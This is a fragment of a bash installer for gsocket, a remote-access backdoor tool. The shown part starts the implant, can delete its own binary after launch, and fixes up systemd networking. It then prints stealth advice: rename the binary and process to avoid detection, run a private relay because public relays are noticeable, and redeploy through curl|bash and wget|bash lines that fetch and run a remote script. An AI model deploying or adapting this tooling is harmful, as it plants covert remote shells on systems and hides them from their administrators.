[[ -n "$GS_FFPID" ]] && {
	unset ok
	echo -en "Using low PID. May take 60 sec before connecting......................"
	OK_OUT "Set ${CDC}GS_NOFFPID=1${CN} to disable"
}

webhooks
dnshook
show_install_config

HOWTO_CONNECT_OUT

# Do this after show_install_config so that user always sees the GS_SECRET.
gs_start

# Give gsnc enough time to read the configuration from its own binary before deleting.
[[ -n "$GS_NOINST" ]] && { sleep 1; rm -f "${DSTBIN:?}"; }

[ -n "$IS_SYSTEMD" ] && [ "$(ip netns identify 2>/dev/null)" != "$(nsenter -t1 -n ip netns identify 2>/dev/null)" ] && {
	WARN "Network systemd's Network Namespace differs. Change ${CDC}${SERVICE_FILE}${CN}:
    ${CDY}ExecStart=nsenter --net=/var/run/netns/$(ip netns identify) ${DSTBIN}
    ${CRY}PLEASE REPORT THIS${CN}" 
}

# Default values are known and easily detected by users/admins.
{ [ -z "$GS_BIN" ] || [ -z "$GS_NAME" ]; } && WARN "🙈 Using default names is easily detectable. Set these for more stealth
    ${CB}GS_BIN='<filename>'${CN}
    ${CDC}GS_NAME='<processname>'${CN}"
[ -z "$GS_HOST" ] && WARN "😱 Using public relays is detectable.
    Run your own relay: ${CB}${CUL}https://github.com/hackerschoice/gsocket-relay/blob/main/README2.md${CN}
    and set ${CDC}GS_HOST='<IP/hostname>'${CN}"

[[ "$GS_URL_DEPLOY" == "https://gsocket.io"* ]] && {
	unset str
	url="https://github.com/hackerschoice/binary/raw/refs/heads/main/gsocket"
	[ -n "$GS_BRANCH" ] && url+="/$GS_BRANCH"
	# [ -n "$GS_HOST" ] && str+="GS_HOST=$GS_HOST "
	# [ -n "$GS_PORT" ] && str+="GS_PORT=$GS_PORT "
	# [ -n "$GS_BEACON" ] && str+="GS_BEACON=$GS_BEACON "
	# [ -n "$X" ] && str+="X=$X "
	WARN "💩 Using ${CB}${CUL}https://gsocket.io/y${CN} is noticeable. Better use
    ${CM}${str}bash -c \"\$(curl -fsSL ${url}/${SCRIPT_DEPLOY_NAME})\"${CN}
    ${CM}${str}bash -c \"\$(wget -qO-  ${url}/${SCRIPT_DEPLOY_NAME})\"${CN}"
}

echo -e "--> ${CW}Join us - https://thc.org/ops${CN}"

exit_code 0
